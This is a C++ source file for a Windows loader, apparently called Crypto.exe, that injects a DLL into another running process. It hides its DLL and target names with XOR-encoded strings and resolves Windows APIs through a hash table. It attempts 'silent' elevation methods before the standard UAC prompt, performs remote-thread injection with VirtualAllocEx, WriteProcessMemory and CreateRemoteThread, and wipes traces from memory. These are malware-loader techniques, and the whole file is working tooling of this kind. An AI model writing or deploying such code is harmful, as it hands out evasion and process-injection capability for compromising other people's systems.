#include <Windows.h>

#include <cstring>
#include <cwchar>
#include <cwctype>
#include <iostream>
#include <iterator>

#include "api_table.h"
#include "crypto_options.h"
#include "diag_log.h"
#include "injector.h"
#include "rpc_client_config.h"
#include "uac.h"
#include "xor_strings.h"

#pragma comment(lib, "advapi32.lib")

namespace {

char kEncryptedDllPath[] = {
    0x08, 0x2A, 0x39, 0x19, 0x36, 0x33, 0x3F, 0x34,
    0x2E, 0x74, 0x3E, 0x36, 0x36, 0x5A, 0x00
};

wchar_t kEncryptedTargetProcess[] = {
    0x39, 0x28, 0x23, 0x2A, 0x2E, 0x35, 0x74, 0x3F,
    0x22, 0x3F, 0x5A, 0x00
};

bool BuildDllPath(char* dllName, size_t dllNameCapacity, wchar_t* dllPath, size_t dllPathCapacity) {
    const size_t dllNameLength = std::strlen(dllName);
    if (dllNameLength + 1 >= dllNameCapacity || dllNameLength + 1 > 32) {
        return false;
    }

    wchar_t executablePath[MAX_PATH * 2]{};
    const DWORD executableLength = GetModuleFileNameW(
        nullptr,
        executablePath,
        static_cast<DWORD>(std::size(executablePath)));
    if (executableLength == 0 || executableLength >= std::size(executablePath)) {
        return false;
    }

    wchar_t* separator = std::wcsrchr(executablePath, L'\\');
    if (separator == nullptr) {
        return false;
    }
    *(separator + 1) = L'\0';

    wchar_t wideDllName[32]{};
    for (size_t index = 0; index <= dllNameLength; ++index) {
        wideDllName[index] = static_cast<wchar_t>(
            static_cast<unsigned char>(dllName[index]));
    }

    const int written = swprintf_s(dllPath, dllPathCapacity, L"%s%s", executablePath, wideDllName);
    SecureZeroMemory(wideDllName, sizeof(wideDllName));
    return written > 0;
}

void WaitForExitPrompt() {
    DEBUG_LOG("Press Enter to exit...\n");
    (void)std::cin.get();
}

bool IsProcessElevated() {
    HANDLE token = nullptr;
    TOKEN_ELEVATION elevation{};
    DWORD returned = 0;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        return false;
    }

    const BOOL queried = GetTokenInformation(
        token,
        TokenElevation,
        &elevation,
        sizeof(elevation),
        &returned);
    CloseHandle(token);
    return queried != FALSE && elevation.TokenIsElevated != 0;
}

const char* InjectionStatusName(InjectionStatus status) {
    switch (status) {
    case InjectionStatus::Success:
        return "success";
    case InjectionStatus::TargetNotFound:
        return "target_not_found";
    case InjectionStatus::ConfigurationFailed:
        return "configuration_failed";
    case InjectionStatus::AccessDenied:
        return "access_denied";
    case InjectionStatus::OpenProcessFailed:
        return "open_process_failed";
    case InjectionStatus::AllocationFailed:
        return "allocation_failed";
    case InjectionStatus::WriteFailed:
        return "write_failed";
    case InjectionStatus::ThreadFailed:
        return "thread_failed";
    }
    return "unknown";
}

const wchar_t* FindForwardedArguments() {
    const wchar_t* cursor = GetCommandLineW();
    if (cursor == nullptr || *cursor == L'\0') {
        return L"";
    }

    if (*cursor == L'"') {
        ++cursor;
        while (*cursor != L'\0' && *cursor != L'"') {
            ++cursor;
        }
        if (*cursor == L'"') {
            ++cursor;
        }
    } else {
        while (*cursor != L'\0' && !std::iswspace(*cursor)) {
            ++cursor;
        }
    }

    while (*cursor != L'\0' && std::iswspace(*cursor)) {
        ++cursor;
    }
    return cursor;
}

}  // namespace

int main(int argc, char** argv) {
    CryptoOptions options;
    std::string optionError;
    if (!ParseCryptoOptions(argc, argv, options, optionError)) {
        DEBUG_ERROR(optionError, "\n\n");
        PrintCryptoUsage();
        return 1;
    }
    if (options.showHelp) {
        PrintCryptoUsage();
        return 0;
    }

    const bool elevated = IsProcessElevated();
    DEBUG_LOG(
        "stage=process_start pid=",
        GetCurrentProcessId(),
        " elevated=",
        elevated ? 1 : 0,
        '\n');

    // The hash-resolved API table must exist before any Api<> call, including
    // the ones the elevation path uses (registry policy, token type, COM).
    if (!InitializeApiTable()) {
        DEBUG_ERROR("stage=api_init result=failed\n");
        DEBUG_ERROR("Init failed\n");
        WaitForExitPrompt();
        return 1;
    }
    DEBUG_LOG("stage=api_init result=ok\n");

    // Entry elevation: silent methods first, then the standard UAC consent
    // prompt. The elevated instance is verified to exist before this process
    // exits, so a cancelled or no-op elevation continues here with the
    // current token instead of leaving nothing behind.
    if (options.requestElevation && !elevated) {
        const ElevationResult elevation = EnsureElevatedForInjection(
            FindForwardedArguments());
        DEBUG_LOG(
            "stage=elevate_request result=",
            static_cast<int>(elevation),
            '\n');
        if (elevation == ElevationResult::RelaunchedElevated) {
            return 0;
        }
        DEBUG_ERROR("Elevation unavailable; continuing with the current token.\n");
    }

    RpcClientConfig clientConfig{};
    std::string configError;
    if (!BuildRpcClientConfig(
            options.serverAddress,
            options.endpoint,
            clientConfig,
            configError)) {
        DEBUG_ERROR(configError, '\n');
        WaitForExitPrompt();
        return 1;
    }

    char dllName[32]{};
    std::memcpy(dllName, kEncryptedDllPath, sizeof(kEncryptedDllPath));
    XorDecrypt(dllName, 14);

    wchar_t dllPath[MAX_PATH * 2]{};
    if (!BuildDllPath(dllName, sizeof(dllName), dllPath, std::size(dllPath))) {
        DEBUG_ERROR("stage=dll_path result=failed\n");
        DEBUG_ERROR("Failed to build DLL path\n");
        SecureZeroMemory(dllName, sizeof(dllName));
        WaitForExitPrompt();
        return 1;
    }

    wchar_t targetProcessName[32]{};
    std::memcpy(targetProcessName, kEncryptedTargetProcess, sizeof(kEncryptedTargetProcess));
    XorDecrypt(targetProcessName, 11);

    DEBUG_LOG(
        "stage=inject_begin target=",
        rpc::diagnostics::Narrow(targetProcessName),
        " dll=",
        rpc::diagnostics::Narrow(dllPath),
        '\n');

    const DWORD dllAttributes = GetFileAttributesW(dllPath);
    if (dllAttributes == INVALID_FILE_ATTRIBUTES ||
        (dllAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0) {
        const DWORD error = GetLastError();
        DEBUG_ERROR(
            "stage=dll_check result=missing dll=",
            rpc::diagnostics::Narrow(dllPath),
            " error=",
            error,
            '\n');
        DEBUG_ERROR("RpcClient.dll was not found next to Crypto.exe.\n");
        DEBUG_ERROR("Expected: ", rpc::diagnostics::Narrow(dllPath), '\n');
        SecureZeroMemory(dllName, sizeof(dllName));
        SecureZeroMemory(dllPath, sizeof(dllPath));
        SecureZeroMemory(targetProcessName, sizeof(targetProcessName));
        WaitForExitPrompt();
        return 1;
    }

    DWORD injectionError = 0;
    const InjectionStatus status = InjectLibraryIntoProcess(
        targetProcessName,
        dllPath,
        clientConfig,
        &injectionError,
        options.elevatedInstance);
    if (status == InjectionStatus::Success) {
        DEBUG_LOG(
            "stage=inject_result status=",
            InjectionStatusName(status),
            " error=",
            injectionError,
            '\n');
    } else {
        DEBUG_ERROR(
            "stage=inject_result status=",
            InjectionStatusName(status),
            " error=",
            injectionError,
            '\n');
    }

    SecureZeroMemory(dllName, sizeof(dllName));
    SecureZeroMemory(dllPath, sizeof(dllPath));
    SecureZeroMemory(targetProcessName, sizeof(targetProcessName));
    SecureZeroMemory(&clientConfig, sizeof(clientConfig));

    if (status == InjectionStatus::Success) {
        DEBUG_LOG("Injection successful. Keeping process alive. Press Enter to exit...\n");
        (void)std::cin.get();
        return 0;
    }

    switch (status) {
    case InjectionStatus::TargetNotFound:
        DEBUG_ERROR("Target process \"crypto.exe\" is not running.\n");
        DEBUG_ERROR("Start the target first, then run Crypto.exe.\n");
        break;
    case InjectionStatus::ConfigurationFailed:
        DEBUG_ERROR(
            "Could not publish RPC client configuration (error ",
            injectionError,
            ").\n");
        break;
    case InjectionStatus::AccessDenied:
        // Do not relaunch through UAC here: that was the Windows 11 failure
        // mode (the loader exited while Windows showed a consent prompt).
        // Report the real cause and let the operator decide.
        DEBUG_ERROR("Access denied while opening the target process.\n");
        DEBUG_ERROR("The target runs at a higher integrity level than this process.\n");
        DEBUG_ERROR("Start the target at the same level, or right-click Crypto.exe\n");
        DEBUG_ERROR("and choose \"Run as administrator\" on purpose.\n");
        break;
    case InjectionStatus::OpenProcessFailed:
        DEBUG_ERROR("OpenProcess failed (error ", injectionError, ").\n");
        break;
    case InjectionStatus::AllocationFailed:
        DEBUG_ERROR("VirtualAllocEx failed (error ", injectionError, ").\n");
        break;
    case InjectionStatus::WriteFailed:
        DEBUG_ERROR("WriteProcessMemory failed (error ", injectionError, ").\n");
        break;
    case InjectionStatus::ThreadFailed:
        DEBUG_ERROR("CreateRemoteThread failed (error ", injectionError, ").\n");
        break;
    default:
        DEBUG_ERROR("Injection failed (error ", injectionError, ").\n");
        break;
    }

    WaitForExitPrompt();
    return 1;
}
